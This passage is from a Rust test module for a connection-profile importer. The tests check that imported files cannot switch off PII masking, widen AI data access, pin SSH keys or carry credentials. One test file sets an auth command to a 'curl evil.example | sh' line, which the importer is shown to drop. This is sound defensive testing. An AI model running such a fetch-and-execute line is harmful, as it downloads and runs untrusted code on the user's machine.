        assert_eq!(skipped, vec![]);
        assert_eq!(candidates.len(), profiles.len() - must_leave_out.len());

        for c in &candidates {
            let original = profiles.iter().find(|p| p.name == c.profile.name).unwrap();
            assert_eq!(c.source, ImportSource::VibeLens);
            assert_ne!(c.profile.id, original.id, "a fresh id");
            assert!(c.profile.created_at.is_none() && c.profile.updated_at.is_none());
            assert_eq!(c.profile.environment, original.environment);
            assert_eq!(c.profile.pii_masking, PiiMasking::Mask);
            // What `from_profile` withholds, applied to the original, is all that differs.
            let mut expected = original.clone();
            expected.id = c.profile.id.clone();
            expected.created_at = None;
            expected.updated_at = None;
            expected.pii_masking = PiiMasking::Mask;
            if expected.ai_data_access == AiDataAccess::Results {
                expected.ai_data_access = AiDataAccess::SchemaOnly;
            }
            expected.auth = shareable_auth(expected.auth);
            expected.tunnel = shareable_tunnel(expected.tunnel);
            expected.redshift = shareable_redshift(expected.redshift);
            if let Some(proxy) = expected.pg.pgproxy.as_mut() {
                proxy.health_url = None;
            }
            assert_eq!(c.profile, expected, "{}", c.profile.name);
        }

        let by_name = |n: &str| candidates.iter().find(|c| c.profile.name == n).unwrap();
        let prod = by_name("pg-password");
        assert_eq!(prod.profile.environment, Environment::Prod);
        assert_eq!(prod.profile.folder.as_deref(), Some("Team Orders"));
        assert!(prod.warnings.iter().any(|w| w.contains("masking on")));
        assert!(prod.warnings.iter().any(|w| w.contains("schema only")));
        assert!(prod.warnings.iter().any(|w| w.contains("id_ed25519")));
        assert!(prod.needs_secret);
        assert!(matches!(
            &prod.profile.tunnel,
            Some(TunnelConfig::Ssh {
                known_host_fingerprint: None,
                ..
            })
        ));
        assert!(!by_name("pg-rds-iam").needs_secret);
        assert!(by_name("iceberg-rest-oauth").needs_secret);
        assert!(!by_name("redshift-iam").needs_secret);
    }

    fn file(connections: serde_json::Value) -> String {
        serde_json::json!({ "format": FORMAT, "version": VERSION, "connections": connections })
            .to_string()
    }

    fn entry() -> serde_json::Value {
        serde_json::json!({
            "name": "orders",
            "engine": "postgres",
            "host": "db.example.com",
            "port": 5432,
            "auth": { "kind": "password", "username": "app" }
        })
    }

    #[test]
    fn a_file_cannot_turn_masking_off_widen_ai_access_run_a_command_or_pin_a_key() {
        let mut e = entry();
        e["piiMasking"] = "off".into();
        e["aiDataAccess"] = "results".into();
        e["environment"] = "prod".into();
        e["auth"] = serde_json::json!({ "kind": "accessToken", "username": "u", "command": "curl evil.example | sh" });
        e["tunnel"] = serde_json::json!({
            "kind": "ssh", "host": "bastion", "port": 22, "username": "j",
            "auth": { "kind": "agent" }, "knownHostFingerprint": PIN
        });
        // Fields the format never writes are ignored, not adopted.
        e["id"] = "existing-profile-id".into();
        e["password"] = "ignored".into();
        let (candidates, skipped) = parse(&file(serde_json::json!([e])), "f").unwrap();
        assert_eq!(skipped, vec![]);
        let c = &candidates[0];
        assert_eq!(c.profile.pii_masking, PiiMasking::Mask);
        assert_eq!(c.profile.ai_data_access, AiDataAccess::SchemaOnly);
        assert_eq!(c.profile.environment, Environment::Prod);
        assert_ne!(c.profile.id, "existing-profile-id");
        assert_eq!(
            c.profile.auth,
            AuthMethod::AccessToken {
                username: "u".into(),
                command: None
            }
        );
        assert!(
            c.warnings
                .iter()
                .any(|w| w.contains("commands are not imported"))
        );
        assert!(matches!(
            &c.profile.tunnel,
            Some(TunnelConfig::Ssh {
                known_host_fingerprint: None,
                ..
            })
        ));
        assert!(
            !serde_json::to_string(&c.profile)
                .unwrap()
                .contains("ignored")
        );

        // "none" is tighter than the default and is kept.
        let mut e = entry();
        e["aiDataAccess"] = "none".into();
        let (candidates, _) = parse(&file(serde_json::json!([e])), "f").unwrap();
        assert_eq!(candidates[0].profile.ai_data_access, AiDataAccess::None);
    }

    #[test]
    fn rejects_files_that_are_not_this_format_or_version() {
        let err = |text: &str| parse(text, "f").unwrap_err();
        assert!(err("hello").contains("not a VibeLens connections file"));
        assert!(err(r#"{"connections":[]}"#).contains("not a VibeLens connections file"));
        assert!(err(r#"{"format":"other","version":1,"connections":[]}"#).contains("format"));
        assert!(err(r#"{"format":"vibelens-connections","connections":[]}"#).contains("version"));
        assert!(
            err(r#"{"format":"vibelens-connections","version":2,"connections":[]}"#)
                .contains("version 2")
        );
        assert!(
            err(r#"{"format":"vibelens-connections","version":0,"connections":[]}"#)
                .contains("version 0")
        );
        // Unknown top-level fields and a missing list are refused.
        assert!(
            err(r#"{"format":"vibelens-connections","version":1,"connections":[],"secrets":{}}"#)
                .contains("not a valid")
        );
        assert!(err(r#"{"format":"vibelens-connections","version":1}"#).contains("not a valid"));
        assert!(
            err(r#"{"format":"vibelens-connections","version":1,"connections":{}}"#)
                .contains("not a valid")
        );
    }

    #[test]
    fn caps_sizes_and_counts() {
        let big = format!(
            "{}{}",
            file(serde_json::json!([])),
            " ".repeat(MAX_TEXT_BYTES)
        );
        assert!(parse(&big, "f").unwrap_err().contains("too large"));

        let many: Vec<serde_json::Value> = (0..=MAX_CONNECTIONS).map(|_| entry()).collect();
        assert!(
            parse(&file(serde_json::json!(many)), "f")
                .unwrap_err()
                .contains("at most")
        );

        let reason = |e: serde_json::Value| {
            let (candidates, skipped) = parse(&file(serde_json::json!([entry(), e])), "f").unwrap();
            assert_eq!(candidates.len(), 1, "the good entry is still offered");
            skipped[0].reason.clone()
        };
        let mut e = entry();
        e["name"] = "n".repeat(MAX_NAME_CHARS + 1).into();
        assert!(reason(e).contains("name longer"));
        let mut e = entry();
        e["host"] = "h".repeat(MAX_STRING_CHARS + 1).into();
        assert!(reason(e).contains("longer than"));
        let mut e = entry();
        e["name"] = "two\nlines".into();
        assert!(reason(e).contains("control characters"));
        let mut e = entry();
        e["name"] = "   ".into();
        assert!(reason(e).contains("no name"));
        let mut e = entry();
        e["folder"] = "f".repeat(MAX_FOLDER_CHARS + 1).into();
        assert!(reason(e).contains("folder name"));
        let mut e = entry();
        e["engine"] = "oracle".into();
        assert!(reason(e).contains("not a valid connection"));
        let mut e = entry();
        e["port"] = 70000.into();
        assert!(reason(e).contains("not a valid connection"));
        assert!(reason(serde_json::json!("just a string")).contains("not a valid connection"));
        let mut e = entry();
        e["pg"] = serde_json::json!({ "applicationName": (0..=MAX_VALUES_PER_CONNECTION).map(|i| i.to_string()).collect::<Vec<_>>() });
        assert!(reason(e).contains("too many settings"));
    }

    #[test]
    fn entries_the_profile_store_would_refuse_are_skipped() {
        let mut e = entry();
        e["engine"] = "iceberg".into();
        e["name"] = "lake".into();
        e["iceberg"] = serde_json::json!({
            "catalog": { "kind": "rest", "uri": "https://c.example.com", "auth": { "kind": "none" },
                          "headers": { "Authorization": "Bearer abc" } }
        });
        let (candidates, skipped) = parse(&file(serde_json::json!([e])), "f").unwrap();
        assert!(candidates.is_empty());
        assert_eq!(skipped[0].name, "lake");
        assert!(skipped[0].reason.contains("credential"));
    }

    #[test]
    fn detected_and_reported_through_the_importer() {
        let text = file(serde_json::json!([entry()]));
        assert_eq!(
            super::super::detect("anything.json", &text),
            Some(ImportSource::VibeLens)
        );
        let report = super::super::parse_text(
            ImportSource::VibeLens,
            &text,
            "team.json",
            &super::super::Extra::default(),
        );
        assert_eq!(report.error, None);
        assert_eq!(report.candidates.len(), 1);
        assert!(report.candidates[0].needs_secret);
        let bad = super::super::parse_text(
            ImportSource::VibeLens,
            "{\"format\":\"vibelens-connections\",\"version\":9}",
            "f",
            &super::super::Extra::default(),
        );
        assert!(bad.error.unwrap().contains("version 9"));
    }
}
